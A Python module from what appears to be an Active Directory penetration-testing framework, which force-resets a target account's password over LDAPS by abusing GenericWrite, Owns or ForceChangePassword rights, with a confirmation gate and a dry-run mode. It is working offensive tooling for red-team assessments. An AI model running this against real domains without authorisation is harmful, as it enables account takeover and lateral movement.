"""access.acl.set-password — abuse GenericWrite / Owns / ForceChangePassword
ExtendedRight to force-reset a principal's password without the old one
(DESIGN.md §5.6 "ACL abuse"). Mirrors `net rpc password` / PowerView's
Set-DomainUserPassword / bloodyAD's `set password`.

STATE_CHANGING: it actually writes `unicodePwd`, so it goes through the
engine's confirmation gate (DESIGN.md §8.2) like every other write action.
Requires an encrypted LDAP channel (connect(use_ssl=True)) — AD refuses this
write over plaintext LDAP.
"""
from __future__ import annotations

from froot.core.module import Finding, Impact, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.ldap_client import LdapClient


class SetPasswordModule(Module):
    id = "access.acl.set-password"
    phase = Phase.ACCESS
    attack_ids = ("T1098",)
    impact = Impact.STATE_CHANGING
    summary = "Force-reset a principal's password by abusing GenericWrite/ForceChangePassword/Owns"
    mirrors = "net rpc password / PowerView Set-DomainUserPassword / bloodyAD set password"
    requires = ("LDAP_REACHABLE", "VALID_CREDENTIAL")
    options = (
        (("--principal",), {"required": True, "help": "account whose password to reset (sAMAccountName or DN)"}),
        (("--new-password",), {"required": True, "help": "new password to set on the target account"}),
    )

    def _resolve_dn(self, ctx: ModuleContext) -> str:
        principal = ctx.params["principal"]
        # Prefer the graph (populated by `enum all`) so operators can pass a
        # plain sAMAccountName; fall back to treating the input as a raw DN
        # for when the graph hasn't been populated yet.
        node = ctx.graph.find_node_by_name(principal)
        return node.id if node else principal

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        dn = self._resolve_dn(ctx)
        new_password = ctx.params["new_password"]

        client = LdapClient(target, ctx.auth).connect(use_ssl=True)
        try:
            client.set_password(dn, new_password)
        finally:
            client.close()

        return ModuleResult(
            findings=[Finding(summary=f"reset password for '{dn}'", severity="high", data={"dn": dn})]
        )

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        dn = self._resolve_dn(ctx)
        return ModuleResult(
            findings=[
                Finding(
                    summary=f"would force-reset the password of '{dn}' over LDAPS (no write performed)"
                )
            ]
        )


default_registry.register(SetPasswordModule())
